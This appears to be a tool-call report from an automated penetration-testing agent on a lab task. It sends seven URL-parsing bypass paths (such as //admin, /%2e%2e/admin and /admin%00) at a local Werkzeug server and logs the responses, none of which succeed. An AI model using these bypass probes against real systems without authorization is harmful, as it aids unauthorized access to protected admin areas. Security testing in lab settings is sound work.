# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-4-2
- **Identifier**: url_parsing_bypass_test
- **Call ID**: 3ETfofCkf75QkovomeroFbQKALm

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32838
concurrent: 5
delay-seconds: 0
exclude-code: ""
https: auto
max-body-size: 4096
method: GET
paths: |-
    /admin/
    //admin
    /./admin
    /%2e%2e/admin
    /admin;.js
    /admin%00
    /ADMIN
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 7
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [5/7] /admin;.js -> Status: 404, Size: 207 bytes
[info] [3/7] /./admin -> Status: 404, Size: 207 bytes
[info] [2/7] //admin -> Status: 403, Size: 213 bytes
[info] [4/7] /%2e%2e/admin -> Status: 404, Size: 207 bytes
[info] [1/7] /admin/ -> Status: 404, Size: 207 bytes
[info] [6/7] /admin%00 -> Status: 404, Size: 207 bytes
[info] [7/7] /ADMIN -> Status: 404, Size: 207 bytes
[info] === Batch Request Summary ===
[info] Total: 7, Success: 7, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-512087845.txt
[info] === Batch HTTP Request Results ===
Total Requests: 7
Successful: 7
Filtered: 0
Errors: 0

--- Request #5 ---
Path: /admin;.js
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.0.6 Python/3.8.20
Date: Sun, 31 May 2026 06:07:36 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #3 ---
Path: /./admin
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.0.6 Python/3.8.20
Date: Sun, 31 May 2026 06:07:36 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #2 ---
Path: //admin
Status: 403
Size: 213 bytes
HTTPS: false
Response:
HTTP/1.1 403 FORBIDDEN
Server: Werkzeug/3.0.6 Python/3.8.20
Date: Sun, 31 May 2026 06:07:36 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 213

<!doctype html>
<html lang=en>
<title>403 Forbidden</title>
<h1>Forbidden</h1>
<p>You don&#39;t have the permission to access the requested resource. It is either read-protected or not readable by the server.</p>


--- Request #4 ---
Path: /%2e%2e/admin
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.0.6 Python/3.8.20
Date: Sun, 31 May 2026 06:07:36 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #1 ---
Path: /admin/
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.0.6 Python/3.8.20
Date: Sun, 31 May 2026 06:07:36 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #6 ---
Path: /admin%00
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.0.6 Python/3.8.20
Date: Sun, 31 May 2026 06:07:36 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #7 ---
Path: /ADMIN
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.0.6 Python/3.8.20
Date: Sun, 31 May 2026 06:07:36 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 5      /admin;.js                                         404      207       
[info] 3      /./admin                                           404      207       
[info] 2      //admin                                            403      213       
[info] 4      /%2e%2e/admin                                      404      207       
[info] 1      /admin/                                            404      207       
[info] 6      /admin%00                                          404      207       
[info] 7      /ADMIN                                             404      207       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
